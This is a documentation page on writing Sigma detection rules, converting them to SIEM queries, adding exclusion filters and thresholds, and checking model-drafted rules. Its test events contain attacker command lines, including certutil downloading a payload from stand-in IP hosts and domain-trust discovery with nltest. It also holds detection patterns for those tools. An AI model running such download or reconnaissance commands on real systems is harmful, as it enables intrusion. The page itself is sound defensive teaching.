---
icon: rule
title: Anatomy of a detection
description: The parts of a Sigma rule, how they convert to SPL, KQL, ES|QL, LogQL and SQL, and when a native query is the better tool.
---

A detection names a behaviour, the log that records it and the conditions that match it. Sigma writes those three parts in YAML, and pySigma converts them into the query language of each SIEM. Every example in these docs converts in the browser on the same backends you'd run in CI. The sections below take the parts of a rule in turn, then show what Sigma adds and costs once exclusions, thresholds and model-written drafts pile up.

<Cards>
<Card title="Sigma documentation" icon="book" href="https://sigmahq.io/docs/basics/rules.html">Every key, modifier and condition, and the specification behind them.</Card>
</Cards>

## One rule, five languages

If you run Splunk and Sentinel, you write each detection twice, in SPL and KQL, and keep the copies in step by hand. [Sigma](https://sigmahq.io/docs/basics/rules.html) is a YAML format for the detection logic itself, and the pySigma converter turns each rule into the query language of whichever SIEM you run.

```sigma live stacked tutorial targets="splunk,esql,kusto@microsoft_xdr,loki,sqlite" focus="6-12"
title: Whoami spawned by a web server
logsource:
  product: windows
  category: process_creation
detection:
  selection:
    ParentImage|endswith:
      - '\w3wp.exe'
      - '\httpd.exe'
      - '\tomcat9.exe'
    Image|endswith: '\whoami.exe'
  condition: selection
level: high
```

The rule looks for `whoami.exe` started by a web server, often the first command an attacker runs after landing a [web shell](https://attack.mitre.org/techniques/T1505/003/). Add `'\nginx.exe'` to the parent list and watch how each language spells the same change.

> [!FIELD] Microsoft Security, 2021
> During the ProxyLogon attacks on Exchange, Microsoft's hunting guidance included a query for [processes started by the IIS worker process](https://www.microsoft.com/en-us/security/blog/2021/03/25/analyzing-attacks-taking-advantage-of-the-exchange-server-vulnerabilities/), `w3wp.exe`, and another for PowerShell started by it. A web server has little reason to start a shell or a discovery tool, so deploy a rule for this parent and child pair early.

These pages treat Sigma as a tool. [Hayabusa](https://github.com/Yamato-Security/hayabusa) and [Chainsaw](https://github.com/WithSecureLabs/chainsaw) run Sigma rules straight over EVTX files during an investigation. Elastic and Splunk publish large rule libraries in their own languages, in [Elastic's detection-rules](https://github.com/elastic/detection-rules) and [Splunk Security Content](https://github.com/splunk/security_content).

## logsource

The rule only names the log, here Windows process creation. Where that log lives is a fact about your SIEM, so your [pipeline](/docs/schemas) supplies it, whether that's an index in Splunk, a data stream in Elastic, a table in your data lake or the `AWSCloudTrail` table in Sentinel. [Log collection](/docs/log-collection) shows the pipeline for each source.

> [!WARNING] Use a standard log source
> A custom name such as `service: aws_logs` converts without an error, but the pipelines can't find it, so the query searches every log or none. Pick one from the [standard log sources](https://sigmahq.io/docs/basics/log-sources.html).

## Selections and modifiers

Keys in one map must all match, and the items of a list match if any one does. In the rule above, `ParentImage` and `Image` must both match, and the parent can be any of the three web servers. A dot reaches into a nested field, so `userIdentity.type` reads `type` inside `userIdentity`, as CloudTrail writes it. Without a modifier the field must equal the value, ignoring case. A modifier after `|`, such as `endswith`, changes the comparison. [Writing detections](/docs/writing) lists the common modifiers and where backends disagree on case.

## condition

The condition combines selections with `and`, `or` and `not`, and `1 of selection_*` refers to several by prefix. The `id`, `level` and other metadata keys matter for review and routing, and [Detection as code](/docs/detection-as-code) covers them.

## Sigma and native queries

Most detections start out readable. Then production adds index names, exclusions and a threshold to the same query string. After a few months you can't tell which part is the detection. Some of it is plumbing, and some is an exclusion someone added at 3 a.m. during an incident.

### One rule

This section builds one detection in three steps, showing the real converted output at each. It starts with a rule that matches seven Windows discovery tools by process path. The target pipelines map its field names to each SIEM's schema, so the rule itself only uses Sigma's names.

```sigma live targets="splunk@splunk_windows,esql@ecs_windows,kusto@microsoft_xdr" focus="9-18"
title: Windows discovery command
id: 327cbf9e-089c-4431-b515-671da6b748db
name: windows_discovery_command
status: experimental
logsource:
  product: windows
  category: process_creation
detection:
  selection:
    Image|endswith:
      - '\whoami.exe'
      - '\nltest.exe'
      - '\systeminfo.exe'
      - '\ipconfig.exe'
      - '\net.exe'
      - '\net1.exe'
      - '\quser.exe'
  condition: selection
level: informational
```
```json events
[
  {"_expect": true, "_note": "An attacker in jsmith's session runs whoami /all from cmd", "Computer": "WS-114.corp.example", "User": "CONTOSO\\jsmith", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "Image": "C:\\Windows\\System32\\whoami.exe", "CommandLine": "whoami /all"},
  {"_expect": true, "_note": "An attacker in jsmith's session lists domain trusts with nltest", "Computer": "WS-114.corp.example", "User": "CONTOSO\\jsmith", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "Image": "C:\\Windows\\System32\\nltest.exe", "CommandLine": "nltest /domain_trusts"},
  {"_expect": false, "_note": "The user jsmith opens Notepad from the desktop", "Computer": "WS-114.corp.example", "User": "CONTOSO\\jsmith", "ParentImage": "C:\\Windows\\explorer.exe", "Image": "C:\\Windows\\System32\\notepad.exe", "CommandLine": "notepad.exe"}
]
```

At this point you can still read every target easily. The Splunk query is one `IN` list of 128 characters, ES|QL spells out seven `ends_with(to_lower(...))` calls, and Defender's KQL names its table. `Image` becomes `process.executable` in Elastic and `FolderPath` in Defender, but those names belong to the pipeline, so they stay out of the rule.

### Exclusions

Your first week in production brings the noise. IT admins run `ipconfig` from their privileged access workstations, and an inventory agent runs `systeminfo` on every host each night. In a native search those exclusions become `NOT` clauses in the middle of the query, whereas Sigma keeps them in a [filter file](/docs/filtering).

Before reading on, try to find the problem with this filter. The last test event is the same `nltest` an attacker ran, but from a stolen admin account on an ordinary workstation.

```sigma live exercise targets="splunk@splunk_windows,esql@ecs_windows" focus="9-18"
title: Windows discovery command
id: 327cbf9e-089c-4431-b515-671da6b748db
name: windows_discovery_command
status: experimental
logsource:
  product: windows
  category: process_creation
detection:
  selection:
    Image|endswith:
      - '\whoami.exe'
      - '\nltest.exe'
      - '\systeminfo.exe'
      - '\ipconfig.exe'
      - '\net.exe'
      - '\net1.exe'
      - '\quser.exe'
  condition: selection
level: informational
```
```json events
[
  {"_expect": true, "_note": "An attacker on workstation WS-114 runs whoami /all from cmd", "Computer": "WS-114.corp.example", "User": "CONTOSO\\jsmith", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "Image": "C:\\Windows\\System32\\whoami.exe", "CommandLine": "whoami /all"},
  {"_expect": false, "_note": "An admin checks network settings from their privileged access workstation", "Computer": "PAW-02.corp.example", "User": "CONTOSO\\adm-lee", "ParentImage": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "Image": "C:\\Windows\\System32\\ipconfig.exe", "CommandLine": "ipconfig /all"},
  {"_expect": false, "_note": "The inventory agent runs systeminfo as SYSTEM to collect hardware details", "Computer": "WS-201.corp.example", "User": "NT AUTHORITY\\SYSTEM", "ParentImage": "C:\\Program Files\\Contoso\\Inventory\\inventory-agent.exe", "Image": "C:\\Windows\\System32\\systeminfo.exe", "CommandLine": "systeminfo /fo csv"},
  {"_expect": true, "_note": "An attacker uses the stolen adm-lee account on a workstation to list trusts", "Computer": "WS-114.corp.example", "User": "CONTOSO\\adm-lee", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "Image": "C:\\Windows\\System32\\nltest.exe", "CommandLine": "nltest /domain_trusts"}
]
```
```yaml filter focus="8-11"
title: Admins and the inventory agent
logsource:
  product: windows
  category: process_creation
filter:
  rules:
    - 327cbf9e-089c-4431-b515-671da6b748db # Windows discovery command
  selection_admins:
    User|startswith: 'CONTOSO\adm-'
  selection_inventory:
    ParentImage: 'C:\Program Files\Contoso\Inventory\inventory-agent.exe'
  condition: not 1 of selection_*
```

The filter trusts any `adm-` account wherever it runs, so the stolen account disappears along with the real admins. You fix it by pairing the account with something the attacker doesn't control, which [Choosing the key](/docs/writing#choosing-the-key) covers in depth. Here admins only work from their privileged access workstations, so the exclusion now requires both the account and a `PAW-` host.

```sigma live targets="splunk@splunk_windows,esql@ecs_windows,kusto@microsoft_xdr" focus="9-18"
title: Windows discovery command
id: 327cbf9e-089c-4431-b515-671da6b748db
name: windows_discovery_command
status: experimental
logsource:
  product: windows
  category: process_creation
detection:
  selection:
    Image|endswith:
      - '\whoami.exe'
      - '\nltest.exe'
      - '\systeminfo.exe'
      - '\ipconfig.exe'
      - '\net.exe'
      - '\net1.exe'
      - '\quser.exe'
  condition: selection
level: informational
```
```json events
[
  {"_expect": true, "_note": "An attacker on workstation WS-114 runs whoami /all from cmd", "Computer": "WS-114.corp.example", "User": "CONTOSO\\jsmith", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "Image": "C:\\Windows\\System32\\whoami.exe", "CommandLine": "whoami /all"},
  {"_expect": false, "_note": "An admin checks network settings from their privileged access workstation", "Computer": "PAW-02.corp.example", "User": "CONTOSO\\adm-lee", "ParentImage": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "Image": "C:\\Windows\\System32\\ipconfig.exe", "CommandLine": "ipconfig /all"},
  {"_expect": false, "_note": "The inventory agent runs systeminfo as SYSTEM to collect hardware details", "Computer": "WS-201.corp.example", "User": "NT AUTHORITY\\SYSTEM", "ParentImage": "C:\\Program Files\\Contoso\\Inventory\\inventory-agent.exe", "Image": "C:\\Windows\\System32\\systeminfo.exe", "CommandLine": "systeminfo /fo csv"},
  {"_expect": true, "_note": "An attacker uses the stolen adm-lee account on a workstation to list trusts", "Computer": "WS-114.corp.example", "User": "CONTOSO\\adm-lee", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "Image": "C:\\Windows\\System32\\nltest.exe", "CommandLine": "nltest /domain_trusts"}
]
```
```yaml filter focus="8-10"
title: Admins on their workstations and the inventory agent
logsource:
  product: windows
  category: process_creation
filter:
  rules:
    - 327cbf9e-089c-4431-b515-671da6b748db # Windows discovery command
  selection_admins:
    User|startswith: 'CONTOSO\adm-'
    Computer|startswith: 'PAW-'
  selection_inventory:
    ParentImage: 'C:\Program Files\Contoso\Inventory\inventory-agent.exe'
  condition: not 1 of selection_*
```
```yaml pipeline target="splunk" focus="6-8"
name: Contoso Splunk indexes
priority: 100
transformations:
  - id: sysmon_index
    type: add_condition
    conditions:
      index: sysmon
      sourcetype: 'XmlWinEventLog:Microsoft-Windows-Sysmon/Operational'
```

You'll see the Splunk tab now carries the index and sourcetype from a site pipeline as well, and that changes the output a lot. The index, the detection, the admin exclusion and the inventory exclusion all share one line of 333 characters, and nothing in it says which part is which. In Sigma they stay three files, each with a title, an owner and its own history.

> [!FIELD] Splunk Threat Research Team, 2021
> Splunk's own detections separate exclusions the same way. The [whoami discovery detection](https://github.com/splunk/security_content/blob/develop/detections/endpoint/system_user_discovery_with_whoami.yml) in ESCU ends with a `system_user_discovery_with_whoami_filter` macro, a placeholder where each customer adds exclusions without editing the detection. Sigma filters apply the same idea across every rule and every backend.

The Defender tab now shows an error instead of a query. The `microsoft_xdr` pipeline rejects the filter's `Computer` field, because its field list for `DeviceProcessEvents` has no entry for that name. You'd fix it there with `DeviceName`. [Advanced hunting](/docs/defender#two-processes-per-row) covers what the pipeline accepts.

### A threshold

A single `whoami` is rarely worth waking you for, but four different discovery commands from one user on one host within ten minutes usually is. A [correlation rule](https://github.com/SigmaHQ/sigma-specification/blob/main/specification/sigma-correlation-rules-specification.md) expresses that threshold and refers to the base rule by name, so the base rule stays unchanged. [Correlation and sequencing](/docs/correlation) covers the other correlation types.

```sigma live targets="splunk@splunk_windows,esql@ecs_windows" focus="22-33"
title: Windows discovery command
id: 327cbf9e-089c-4431-b515-671da6b748db
name: windows_discovery_command
status: experimental
logsource:
  product: windows
  category: process_creation
detection:
  selection:
    Image|endswith:
      - '\whoami.exe'
      - '\nltest.exe'
      - '\systeminfo.exe'
      - '\ipconfig.exe'
      - '\net.exe'
      - '\net1.exe'
      - '\quser.exe'
  condition: selection
level: informational
---
title: Discovery burst on one host
correlation:
  type: value_count
  rules:
    - windows_discovery_command
  group-by:
    - Computer
    - User
  timespan: 10m
  condition:
    field: Image
    gte: 4
level: high
```
```yaml filter
title: Admins on their workstations and the inventory agent
logsource:
  product: windows
  category: process_creation
filter:
  rules:
    - 327cbf9e-089c-4431-b515-671da6b748db # Windows discovery command
  selection_admins:
    User|startswith: 'CONTOSO\adm-'
    Computer|startswith: 'PAW-'
  selection_inventory:
    ParentImage: 'C:\Program Files\Contoso\Inventory\inventory-agent.exe'
  condition: not 1 of selection_*
```
```yaml pipeline target="splunk"
name: Contoso Splunk indexes
priority: 100
transformations:
  - id: sysmon_index
    type: add_condition
    conditions:
      index: sysmon
      sourcetype: 'XmlWinEventLog:Microsoft-Windows-Sysmon/Operational'
```

Splunk adds `bin`, `stats dc(Image)` and a final `search value_count >= 4`, and ES|QL adds `date_trunc` buckets and `count_distinct`. The threshold now comes on the last line while the exclusions are still buried in the middle of the first. This block has no test events because the evaluator doesn't count across events. [Password spraying](/docs/deeper/spraying) has an explorer for correlation windows if you want to see the counting at work.

### Query size per step

Here are the character counts of the real converted queries at each step. The Splunk column counts every row with the site's index pipeline, which the first block on this page doesn't apply, so its first row is longer than the 128 characters shown there.

| Step | Sigma | Splunk | ES&#124;QL |
| --- | --- | --- | --- |
| One rule | 19 lines, 1 file | 210 characters | 469 characters |
| Exclusions | + 13 lines, 1 new file | 333 characters | 700 characters |
| A threshold | + 13 lines, 1 new file | 438 characters | 891 characters |

At 891 characters the ES|QL query is still short. It mixes one author's intent with decisions from three other teams, none of them labelled, so the next reviewer has to work out who wanted what.

| Task | Sigma | Native query |
| --- | --- | --- |
| Review an exclusion | A two-line diff in a titled filter file | A changed character range in a long string |
| Ownership | Engineers own rules, the platform team owns pipelines, the SOC (security operations centre) owns filters | Three teams edit the same line |
| Add a new agent exclusion | One line in one filter that names every rule | Find and edit every search that mentions it |
| Move SIEMs | Change the pipeline once | Rewrite every detection |

The generated queries belong in the repository too, regenerated by CI, so a reviewer sees both the intent and the exact query in one pull request.

## Model-written rules

Models write SPL and KQL in seconds, and Microsoft's own documentation asks you to [review the generated query](https://learn.microsoft.com/en-us/defender-xdr/advanced-hunting-security-copilot-query-assistant) before acting on it. That review is far easier on a short Sigma rule than on 891 characters of generated query. Models also mix schemas, and the draft below shows the usual result, with sensible tags and level and a field name that exists nowhere.

```sigma live exercise targets="kusto@microsoft_xdr,splunk,esql" focus="9-12"
title: Certutil downloads a file
tags:
  - attack.command-and-control
  - attack.t1105
logsource:
  product: windows
  category: process_creation
detection:
  selection:
    Image|endswith: '\certutil.exe'
    CommandLineArguments|contains|all:
      - 'urlcache'
      - 'http'
  condition: selection
level: high
```
```json events
[
  {"_expect": true, "_note": "An attacker uses certutil to download a payload to the Public folder", "Image": "C:\\Windows\\System32\\certutil.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "certutil.exe -urlcache -split -f http://203.0.113.7/payload.exe C:\\Users\\Public\\p.exe"},
  {"_expect": true, "_note": "An attacker downloads with certutil from PowerShell, writing URLCache in capitals", "Image": "C:\\Windows\\System32\\certutil.exe", "ParentImage": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "CommandLine": "certutil -URLCache -f https://198.51.100.20/update.dat update.dat"},
  {"_expect": false, "_note": "A user inspects a downloaded certificate with certutil -dump", "Image": "C:\\Windows\\System32\\certutil.exe", "ParentImage": "C:\\Windows\\explorer.exe", "CommandLine": "certutil -dump C:\\Users\\jsmith\\Downloads\\contoso.cer"}
]
```

Defender XDR refuses to convert, because the `microsoft_xdr` pipeline checks every field against `DeviceProcessEvents`. Splunk and ES|QL convert without complaint, though, into queries that would run on schedule and return nothing. Before reading on, try to fix the field name in the editor.

## Catching it before deployment

You fix it with `CommandLine`, which is the [taxonomy](https://github.com/SigmaHQ/sigma-specification/blob/main/specification/sigma-appendix-taxonomy.md) name for the command line in process creation events.

```sigma live targets="kusto@microsoft_xdr,splunk,esql" focus="9-12"
title: Certutil downloads a file
tags:
  - attack.command-and-control
  - attack.t1105
logsource:
  product: windows
  category: process_creation
detection:
  selection:
    Image|endswith: '\certutil.exe'
    CommandLine|contains|all:
      - 'urlcache'
      - 'http'
  condition: selection
level: high
```
```json events
[
  {"_expect": true, "_note": "An attacker uses certutil to download a payload to the Public folder", "Image": "C:\\Windows\\System32\\certutil.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "certutil.exe -urlcache -split -f http://203.0.113.7/payload.exe C:\\Users\\Public\\p.exe"},
  {"_expect": true, "_note": "An attacker downloads with certutil from PowerShell, writing URLCache in capitals", "Image": "C:\\Windows\\System32\\certutil.exe", "ParentImage": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "CommandLine": "certutil -URLCache -f https://198.51.100.20/update.dat update.dat"},
  {"_expect": false, "_note": "A user inspects a downloaded certificate with certutil -dump", "Image": "C:\\Windows\\System32\\certutil.exe", "ParentImage": "C:\\Windows\\explorer.exe", "CommandLine": "certutil -dump C:\\Users\\jsmith\\Downloads\\contoso.cer"}
]
```

Your strict pipeline only catches names that exist nowhere, which leaves you open to a harder mistake. A model fluent in Defender KQL may write `ProcessCommandLine`, which is a real column, and `microsoft_xdr` passes it through as `ProcessCommandLine contains "urlcache"`. On Splunk the same name becomes a field Sysmon data doesn't have. Only the test events, written in the Sigma schema, fail on every target, so each gate below catches something the others miss.

| Gate | Catches |
| --- | --- |
| `sigma check` | Invented ATT&CK tags such as `attack.t1218.099` |
| A pipeline that [fails on unmapped fields](/docs/schemas#failing-on-unknown-fields) | Field names that exist nowhere, for one SIEM |
| Graded test events | Real field names from the wrong schema, on every SIEM |

> [!WARNING] A clean conversion is not a working rule
> Most backends turn any field name into a query. Treat "it converted" as a syntax check only.

## Grounding the model

When you ask a model for a rule, you should give it the threat report, the closest [SigmaHQ rules](https://github.com/SigmaHQ/sigma) and the log source's field list, and ask for a rule with `falsepositives`, `level` and graded events. The research points the same way. [SigmaGen](https://ctid.mitre.org/events/apac-2025/07%20-%20SigmaGen.pdf) and [SIGMERGE](https://www.usenix.org/conference/usenixsecurity26/presentation/cai) both start from known good rules, because general models get the syntax and the ATT&CK mappings wrong when left to themselves.

> [!FIELD] Microsoft, 2026
> Microsoft's [CTI-REALM benchmark](https://www.microsoft.com/en-us/security/blog/2026/03/20/cti-realm-a-new-benchmark-for-end-to-end-detection-rule-generation-with-ai-agents/) scores agents that read a threat report and write Sigma and KQL against emulated attacks. Removing the tools that ground the agent in real schemas and data made every model worse.

Conversion is the other half of the argument. A backend gives the same query for the same rule, pipeline and version, so you test it once. A model translating SPL to KQL may answer differently each day. Once the draft exists, run `sigma check`, convert with a strict pipeline, test against the rule's events and a sample of real data, and review the Sigma diff in a pull request like any other change. [Testing and deployment](/docs/detection-as-code/deployment) has the workflow.

That repeatability only holds while your versions stay put. pySigma-backend-elasticsearch 2.2.1 converts `CommandLine|contains: 'urlcache'` to ``CommandLine like "*urlcache*"``, and 2.3.0 converts the same rule to ``to_lower(`CommandLine`) like "*urlcache*"``, so one minor release rewrote every ES|QL query in your repository. You should pin each backend version in `requirements.txt` and commit the generated queries, as an upgrade then shows up as one reviewable diff instead of a change in alert volume.

## Native queries for hunting

Use Sigma for the detections you keep, and skip it for one-off queries. A 2 a.m. hunting question needs a query that runs once, so let the assistant write it natively. Joins across tables, lookups against asset data and baselines also belong in the native language, kept in version control with test data.

## References

- [Sigma documentation: rules](https://sigmahq.io/docs/basics/rules.html)
- [Sigma rule specification](https://github.com/SigmaHQ/sigma-specification)
- [Sigma modifiers](https://sigmahq.io/docs/basics/modifiers.html)
- [Sigma conditions](https://sigmahq.io/docs/basics/conditions.html)
- [Sigma log sources](https://sigmahq.io/docs/basics/log-sources.html)
- [Sigma taxonomy appendix](https://github.com/SigmaHQ/sigma-specification/blob/main/specification/sigma-appendix-taxonomy.md)
- [pySigma](https://github.com/SigmaHQ/pySigma)
- [pySigma backends](https://sigmahq.io/docs/digging-deeper/backends.html)
- [SigmaHQ rule repository](https://github.com/SigmaHQ/sigma)
- [ATT&CK T1505.003: Web Shell](https://attack.mitre.org/techniques/T1505/003/)
- [Microsoft: Analyzing attacks on Exchange Server vulnerabilities (2021)](https://www.microsoft.com/en-us/security/blog/2021/03/25/analyzing-attacks-taking-advantage-of-the-exchange-server-vulnerabilities/)
- [SigmaHQ: Webshell Detection With Command Line Keywords](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_webshell_recon_commands_and_processes.yml)
- [Splunk ESCU: System User Discovery With Whoami](https://github.com/splunk/security_content/blob/develop/detections/endpoint/system_user_discovery_with_whoami.yml)
- [Microsoft: Security Copilot query assistant in advanced hunting](https://learn.microsoft.com/en-us/defender-xdr/advanced-hunting-security-copilot-query-assistant)
- [Cai et al., From Texts to Rules (USENIX Security 2026)](https://www.usenix.org/conference/usenixsecurity26/presentation/cai)
- [MITRE CTID: SigmaGen (APAC workshop, 2025)](https://ctid.mitre.org/events/apac-2025/07%20-%20SigmaGen.pdf)
- [SigmaHQ: pySigma-backend-elasticsearch v2.3.0 release notes](https://github.com/SigmaHQ/pySigma-backend-elasticsearch/releases/tag/v2.3.0)
- [Microsoft: CTI-REALM benchmark](https://www.microsoft.com/en-us/security/blog/2026/03/20/cti-realm-a-new-benchmark-for-end-to-end-detection-rule-generation-with-ai-agents/)
